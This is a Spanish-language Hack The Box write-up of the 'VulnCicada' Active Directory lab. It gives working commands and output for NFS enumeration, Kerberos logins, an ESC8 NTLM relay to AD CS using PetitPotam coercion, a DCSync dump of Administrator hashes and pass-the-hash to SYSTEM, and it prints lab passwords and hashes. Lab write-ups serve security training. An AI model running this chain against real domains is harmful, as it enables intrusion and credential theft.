---
creator: nohh022
pubDatetime: 2026-12-06T01:00:00Z
title: VulnCicada HTB
slug: vulncicada-htb
platform: HTB
ogImage: ../../assets/images/htb/vulncicada/vulncicada.jpg
featured: false
tags:
  - windows server 
  - active directory
  - rpcbind
  - esc8
  - dcsync
description:
  Write up de la máquina VulnCicada de la plataforma Hack The Box (HTB)
---

## Información General

![logo](../../assets/images/htb/vulncicada/vulncicada.jpg)

## Table of contents

## Enumeración

La máquina VulnCicada tiene la ip **10.129.234.48**  

### Descubrimiento de Puertos

Vamos a empezar enumerando todos los puertos abiertos de la máquina, así como los servicios y las versiones que se están ejecutando en ellos mediante la herramienta **nmap**.

```bash
nmap -sS -p- --open -sCV --min-rate 5000 -n -Pn -oN target 10.129.234.48

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows Server
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: XXXX-XX-XX XX:XX:XXZ)
111/tcp   open  rpcbind       2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/tcp6  rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  2,3,4        111/udp6  rpcbind
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100003  2,3,4       2049/tcp   nfs
|   100003  2,3,4       2049/tcp6  nfs
|   100005  1,2,3       2049/tcp   mountd
|   100005  1,2,3       2049/tcp6  mountd
|   100005  1,2,3       2049/udp   mountd
|   100005  1,2,3       2049/udp6  mountd
|   100021  1,2,3,4     2049/tcp   nlockmgr
|   100021  1,2,3,4     2049/tcp6  nlockmgr
|   100021  1,2,3,4     2049/udp   nlockmgr
|   100021  1,2,3,4     2049/udp6  nlockmgr
|   100024  1           2049/tcp   status
|   100024  1           2049/tcp6  status
|   100024  1           2049/udp   status
|_  100024  1           2049/udp6  status
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
2049/tcp  open  nlockmgr      1-4 (RPC #100021)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-04T16:35:12+00:00; -1h00m00s from scanner time.
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
9389/tcp  open  mc-nmf        .NET Message Framing
49306/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
Service Info: Host: DC-JPQ225; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -1h00m00s, deviation: 0s, median: -1h00m00s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 20XX-XX-XXTXX:XX:XX
|_  start_date: N/A
```

### Sincronización horario Windows Server

En el análisis de **nmap** observamos un **clock-skew**, es decir, hay un desfase entre la hora del Windows Server y la de nuestra máquina. Para solucionarlo, deshabilitamos la sincronización automática con **timedatectl** y sincronizamos la hora con el Windows Server mediante **rdate**.

```bash
sudo timedatectl set-ntp off
sudo rdate -n 10.129.234.48
```

### Rpcbind

**Rpcbind** es un servicio que actúa como directorio para el **Remote Procedure Call** (**RPC**).  Al encontrase expuesto podemos consultar los servicios RPC registrados y obtener información sobre los servicios disponibles en el sistema.

Si encontramos algún servicio **NFS** (**Network File System**) podremos enumerar los directorios exportados y comprobar cuáles son accesibles.

```bash
showmount -e 10.129.234.48                                                   

Export list for 10.129.234.48:
/profiles (everyone)
```

Encontramos el recurso **profiles**. Para revisar su contenido, creamos un directorio **mnt** en nuestro directorio de trabajo y en él montamos **profiles**.


```bash
mkdir mnt
sudo mount -t nfs 10.129.234.48:/profiles ./mnt
```

A continuación, listamos el contenido de **profiles**.

```bash
ls -la mnt 
drwxrwxrwx nobody nogroup 4.0 KB Tue Jun  3 06:21:17 2025  .
drwxrwxr-x kali   kali    4.0 KB Fri Dec  4 12:44:55 2026  ..
drwxrwxrwx nobody nogroup  64 B  Sun Sep 15 09:25:16 2024  Administrator
drwxrwxrwx nobody nogroup  64 B  Fri Sep 13 11:29:28 2024  Daniel.Marshall
drwxrwxrwx nobody nogroup  64 B  Fri Sep 13 11:29:28 2024  Debra.Wright
drwxrwxrwx nobody nogroup  64 B  Fri Sep 13 11:30:51 2024  Jane.Carter
drwxrwxrwx nobody nogroup  64 B  Fri Sep 13 11:29:28 2024  Jordan.Francis
drwxrwxrwx nobody nogroup  64 B  Fri Sep 13 11:29:28 2024  Joyce.Andrews
drwxrwxrwx nobody nogroup  64 B  Fri Sep 13 11:29:28 2024  Katie.Ward
drwxrwxrwx nobody nogroup  64 B  Fri Sep 13 11:29:28 2024  Megan.Simpson
drwxrwxrwx nobody nogroup  64 B  Fri Sep 13 11:29:28 2024  Richard.Gibbons
drwxrwxrwx nobody nogroup  64 B  Sun Sep 15 09:25:59 2024  Rosie.Powell
drwxrwxrwx nobody nogroup  64 B  Fri Sep 13 11:29:28 2024  Shirley.West
```

```bash
ls -la mnt/Administrator 
total 1461
drwxrwxrwx+ 2 nobody nogroup      64 Sep 15  2024 .
drwxrwxrwx+ 2 nobody nogroup    4096 Jun  3  2025 ..
drwx------+ 2 nobody nogroup      64 Sep 15  2024 Documents
-rwxrwxrwx+ 1 nobody nogroup 1490573 Sep 13  2024 vacation.png

ls -la mnt/Rosie.Powell 
total 1797
drwxrwxrwx+ 2 nobody nogroup      64 Sep 15  2024 .
drwxrwxrwx+ 2 nobody nogroup    4096 Jun  3  2025 ..
drwx------+ 2 nobody nogroup      64 Sep 15  2024 Documents
-rwx------+ 1 nobody nogroup 1832505 Sep 13  2024 marketing.png
```

**Nota:** en el caso de tener problemas de privilegios, ejecutar los comandos como **root**.


Encontramos dos imágenes, una pertenenciente al usuario **Administrator** y la otra a **Rosie.Powell**. Copiamos ambas imágenes a nuestro equipo y desmontamos el recurso **profiles**.

``` bash
sudo umount ./mnt
```

En la imagen de **Rosie.Powell** encontramos la contraseña **Cicada123**

![password-marketing](../../assets/images/htb/vulncicada/password-marketing.jpg)

### Samba

Agregamos los dominios **cicada.vl** y **DC-JPQ225.cicada.vl** junto a la ip de la máquina a nuestro **/etc/hosts**.

```bash
echo '10.129.234.48 DC-JPQ225.cicada.vl cicada.vl' | tee -a /etc/hosts
```

Comprobando la validez de las credenciales obtenidas de **Rosie.Powell** nos devuelve `STATUS_NOT_SUPPORTED`.

```bash
xc smb DC-JPQ225.cicada.vl -u 'Rosie.Powell' -p 'Cicada123'   
SMB         10.129.234.48   445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.234.48   445    DC-JPQ225        [-] cicada.vl\Rosie.Powell:Cicada123 STATUS_NOT_SUPPORTED 
```

Este error puede estar relacionado con el mecanismo de autenticación del servicio. Es posible que requiera autenticación mediante **Kerberos**.

Repetimos la validación de credenciales añadiendo la opción `-k`, que le indica a **NetExec** que emplee **Kerberos** para la autenticación.

```bash
nxc smb DC-JPQ225.cicada.vl -u 'Rosie.Powell' -p 'Cicada123' -k
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [+] cicada.vl\Rosie.Powell:Cicada123
```

Las credenciales son válidas. Por lo tanto, enumeramos los directorios del servicio **Samba** a través de la autenticación de **Kerberos**.

```bash
nxc smb DC-JPQ225.cicada.vl -u 'Rosie.Powell' -p 'Cicada123' -k --shares
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [+] cicada.vl\Rosie.Powell:Cicada123 
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [*] Enumerated shares
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        Share           Permissions     Remark
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        -----           -----------     ------
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        ADMIN$                          Remote Admin
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        C$                              Default share
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        CertEnroll      READ            Active Directory Certificate Services share
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        IPC$            READ            Remote IPC
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        NETLOGON        READ            Logon server share 
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        profiles$       READ,WRITE      
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        SYSVOL          READ            Logon server share
```

Tenemos dos directorios interesantes:
- **CertEnroll**: directorio asociado a **Active Directory Certificate Services** (**AD CS**).
- **profiles$**: recurso disponible en **rpcbind**.

Vamos a conectarnos a samba para revisar ambos. Para poder usar la autenticación de **Kerberos**, solicitamos un **Ticket Granting Ticket** (**TGT**) para nuestro usuario.

```bash
nxc smb DC-JPQ225.cicada.vl -u 'Rosie.Powell' -p 'Cicada123' -k --generate-tgt 'Rosie.Powell'
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [+] cicada.vl\Rosie.Powell:Cicada123 
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [+] TGT saved to: Rosie.Powell.ccache
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [+] Run the following command to use the TGT: export KRB5CCNAME=Rosie.Powell.ccache
```

El **TGT** se almacena en un archivo .ccache, cuya ruta guardamos en una variable de entorno.

```bash
export KRB5CCNAME=Rosie.Powell.ccache
```

**Nota:** Si cambiamos de directorio al ejecutar los comandos, la variable KRB5CCNAME no encontrará el caché de Kerberos, ya que no le hemos asignado una ruta absoluta.

Con **klist** revisamos que el ticket se ha guardado en el caché de Kerberos.

```bash
klist
Ticket cache: FILE:Rosie.Powell.ccache
Default principal: Rosie.Powell@CICADA.VL
```

Por último, nos conectamos con el **TGT** a Samba y listamos el contenido de **CertEnroll** y **profiles$**.

```bash 
impacket-smbclient -k DC-JPQ225.cicada.vl

# shares
Share Name                Type            Comment
----------------------------------------------------------------------
ADMIN$                    DISK (SPECIAL)  Remote Admin
C$                        DISK (SPECIAL)  Default share
CertEnroll                DISK            Active Directory Certificate Services share
IPC$                      IPC (SPECIAL)   Remote IPC
NETLOGON                  DISK            Logon server share 
profiles$                 DISK            
SYSVOL                    DISK            Logon server share 

# use CertEnroll
# ls
drw-rw-rw-          0  Fri Dec  4 11:37:11 2026 .
drw-rw-rw-          0  Fri Sep 13 11:17:59 2024 ..
-rw-rw-rw-        741  Fri Dec  4 11:32:03 2026 cicada-DC-JPQ225-CA(1)+.crl
-rw-rw-rw-        941  Fri Dec  4 11:32:03 2026 cicada-DC-JPQ225-CA(1).crl
<SNIP>

# use profiles$
# ls
drw-rw-rw-          0  Fri Dec  4 12:21:10 2026 .
drw-rw-rw-          0  Fri Apr 11 01:56:17 2025 ..
drw-rw-rw-          0  Sun Sep 15 09:25:16 2024 Administrator
drw-rw-rw-          0  Fri Sep 13 11:51:22 2024 Daniel.Marshall
drw-rw-rw-          0  Fri Sep 13 11:51:22 2024 Debra.Wright
drw-rw-rw-          0  Fri Sep 13 11:51:22 2024 Jane.Carter
drw-rw-rw-          0  Fri Sep 13 11:51:22 2024 Jordan.Francis
drw-rw-rw-          0  Fri Sep 13 11:51:22 2024 Joyce.Andrews
drw-rw-rw-          0  Fri Sep 13 11:51:22 2024 Katie.Ward
drw-rw-rw-          0  Fri Sep 13 11:51:22 2024 Megan.Simpson
drw-rw-rw-          0  Fri Sep 13 11:51:22 2024 Richard.Gibbons
drw-rw-rw-          0  Sun Sep 15 09:25:59 2024 Rosie.Powell
drw-rw-rw-          0  Fri Sep 13 11:51:22 2024 Shirley.West
```

Descubrimos:
- En **profiles$** se encuentra el mismo contenido que encontramos anteriormente.
- En **CertEnroll** aparecen muchos archivos con extensión **.crl** (**Certificate Revocation List**).

Al encontrar información relacionada con certificados, vamos a usar certipy-ad para enumerar vulnerabilidades en **AD CS**.

```bash
certipy-ad find -dc-ip 10.129.234.48 -u 'Rosie.Powell' -p 'Cicada123' -target DC-JPQ225.cicada.vl -k  -vulnerable -stdout

<SNIP>
Certificate Authorities
  0
    CA Name                             : cicada-DC-JPQ225-CA
    DNS Name                            : DC-JPQ225.cicada.vl
    Certificate Subject                 : CN=cicada-DC-JPQ225-CA, DC=cicada, DC=vl
    Certificate Serial Number           : 63821914EAF61CB9475BBAE9900B3AED
    Certificate Validity Start          : 20XX-XX-XX XX:XX:XX00:00
    Certificate Validity End            : 2XXX--XX XX:XX:XX00:00
    Web Enrollment
      HTTP
        Enabled                         : True
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : CICADA.VL\Administrators
      Access Rights
        ManageCa                        : CICADA.VL\Administrators
                                          CICADA.VL\Domain Admins
                                          CICADA.VL\Enterprise Admins
        ManageCertificates              : CICADA.VL\Administrators
                                          CICADA.VL\Domain Admins
                                          CICADA.VL\Enterprise Admins
        Enroll                          : CICADA.VL\Authenticated Users
    [!] Vulnerabilities
      ESC8                              : Web Enrollment is enabled over HTTP.
Certificate Templates                   : [!] Could not find any certificate templates
```  

Se encuentra la vulnerabilidad **ESC8**.

## Explotación
### ESC8 - NTLM Relay to AD CS Web Enrollment

**ESC8** es una vulnerabilidad que permite abusar de una configuración insegura de **AD CS** para retransmitir autenticaciones **NTLM** y obtener certificados para suplantar identidades dentro del dominio.

- https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc8-ntlm-relay-to-ad-cs-web-enrollment

- https://www.synacktiv.com/publications/relaying-kerberos-over-smb-using-krbrelayx.html


Para realizar este ataque, primero vamos a añadir un registro de **DNS** que apunte a nuesta ip.

```bash
bloodyad -u Rosie.Powell -p Cicada123 -d cicada.vl -k --host 'DC-JPQ225.cicada.vl' \
  add dnsRecord DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA 10.XX.XX.XX

[+] Adding "DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA" to "DC=cicada.vl,CN=MicrosoftDNS,DC=DomainDnsZones,DC=cicada,DC=vl"
[+] DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA has been successfully added
```

A continuación, vamos a hacer que el servidor se autentique contra nosotros para obtener un certificado válido emitido a su nombre.

Utilizamos **impacket-ntlmrelayx**, pero la versión actual nos arroja un error referente a la librería OpenSSL de python. Para solucionarlo, creamos un entorno virtual, instalamos la versión 25.3 de OpenSSL e impacket.

```bash
python3 -m venv venv

source venv/bin/activate

pip3 install 'pyOpenSSl==25.3.0'
pip3 install impacket
```

Iniciamos **impacket-ntlmrelayx** configurándolo para que, una vez capturado el **NTLM**, lo utilice para solicitar el certificado. .

```bash
impacket-ntlmrelayx -t http://DC-JPQ225.cicada.vl/certsrv/certfnsh.asp --template DomainController -smb2support --adcs
```

Mediante el módulo **coerce_plus** y su método **PetitPotam** de **NetExec**, provocamos que el servidor se autentique contra el registro DNS que habíamos añadido.

```bash
nxc smb DC-JPQ225.cicada.vl -u 'Rosie.Powell' -p 'Cicada123' -k \
  -M coerce_plus -o LISTENER=DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA METHOD=PetitPotam

SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [+] cicada.vl\Rosie.Powell:Cicada123 
COERCE_PLUS DC-JPQ225.cicada.vl 445    DC-JPQ225        VULNERABLE, PetitPotam
COERCE_PLUS DC-JPQ225.cicada.vl 445    DC-JPQ225        Exploit Success, efsrpc\EfsRpcAddUsersToFile
```

De esta forma, **impacket-ntlmrelayx** realiza el proceso de **NTLM relay** y obtiene un certificado, que queda almacenado en el archivo  **DC-JPQ225.cicada.vl.pfx**

```bash
<SNIP>
[*] (SMB): Received connection from 10.129.234.48, attacking target http://DC-JPQ225.cicada.vl
[*] HTTP server returned error code 200, treating as a successful login
[*] (SMB): Authenticating connection from /@10.129.234.48 against http://DC-JPQ225.cicada.vl SUCCEED [1]
[*] (SMB): Received connection from 10.129.234.48, attacking target http://DC-JPQ225.cicada.vl
[*] HTTP server returned error code 200, treating as a successful login
[*] (SMB): Authenticating connection from /@10.129.234.48 against http://DC-JPQ225.cicada.vl SUCCEED [2]
[*] http:///@dc-jpq225.cicada.vl [1] -> Using template name: DomainController
[*] http:///@dc-jpq225.cicada.vl [1] -> Generating CSR...
[*] http:///@dc-jpq225.cicada.vl [1] -> CSR generated!
[*] http:///@dc-jpq225.cicada.vl [1] -> Getting certificate...
[*] http:///@dc-jpq225.cicada.vl [2] -> Skipping user  since attack was already performed
[*] http:///@dc-jpq225.cicada.vl [1] -> GOT CERTIFICATE! ID 88
[*] http:///@dc-jpq225.cicada.vl [1] -> Writing PKCS#12 certificate to ./DC-JPQ225.cicada.vl.pfx
[*] http:///@dc-jpq225.cicada.vl [1] -> Certificate successfully written to file
```


### DCSync Attack

Ya que disponemos del certificado del  **DC-JPQ225**, vamos a realizar un **DCSync Attack** para suplantar al DC y obtener el hash del usuario Administrator.

Para ello, nos autenticamos empleando el certificado obtenido.

```bash
certipy-ad auth -pfx DC-JPQ225.cicada.vl.pfx -dc-ip '10.129.234.48'

[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC-JPQ225.cicada.vl'
[*]     Security Extension SID: 'S-1-5-21-687703393-1447795882-66098247-1000'
[*] Using principal: 'dc-jpq225$@cicada.vl'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc-jpq225.ccache'
[*] Wrote credential cache to 'dc-jpq225.ccache'
[*] Trying to retrieve NT hash for 'dc-jpq225$'
[*] Got hash for 'dc-jpq225$@cicada.vl': aad3b435b51404eeaad3b435b51404ee:a65952c664e9cf5de60195626edbeee3
```

Obtenemos un archivo **.ccache** que contiene el ticket de **Kerberos**, cuya ruta guardamos en una variable de entorno.

```bash
export KRB5CCNAME=dc-jpq225.ccache 
```

**Nota:** Lo dicho anteriormente, si no cambiamos de directorio la variable KRB5CCNAME no encontrará el caché de Kerberos.

Empleamos **impacket-secretsdump** para extraer el **NTLM Hash** del usuario **Administrator**.

```bash
impacket-secretsdump -k -no-pass cicada.vl/dc-jpq225\$@DC-JPQ225.cicada.vl -just-dc-user Administrator 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:85a0da53871a9d56b6cd05deda3a5e87:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:f9181ec2240a0d172816f3b5a185b6e3e0ba773eae2c93a581d9415347153e1a
Administrator:aes128-cts-hmac-sha1-96:926e5da4d5cd0be6e1cea21769bb35a4
Administrator:des-cbc-md5:fd2a29621f3e7604
[*] Cleaning up...
```

Sólo nos queda conectarnos al servidor. Para ello, eliminamos la variable de entorno que contenía el anterior ticket.

```bash
unset KRB5CCNAME
```

Y realizamos un **Pass The Hash** (**PTH**) con el **NTLM Hash** del usuario **Administrator**.

```bash
impacket-psexec cicada.vl/Administrator@DC-JPQ225.cicada.vl -k -hashes :85a0da53871a9d56b6cd05deda3a5e87 

C:\Windows\system32> whoami
nt authority\system

C:\Windows\system32> dir C:\Users\Administrator\Desktop
 Volume in drive C has no label.
 Volume Serial Number is D614-4931

 Directory of C:\Users\Administrator\Desktop

04/10/2025  10:00 PM    <DIR>          .
09/13/2024  08:10 AM    <DIR>          ..
09/15/2024  05:26 AM             2,304 Microsoft Edge.lnk
12/05/2026  12:23 AM                34 root.txt
12/05/2026  12:23 AM                34 user.txt
               3 File(s)          2,372 bytes
               2 Dir(s)   3,455,463,424 bytes free
```
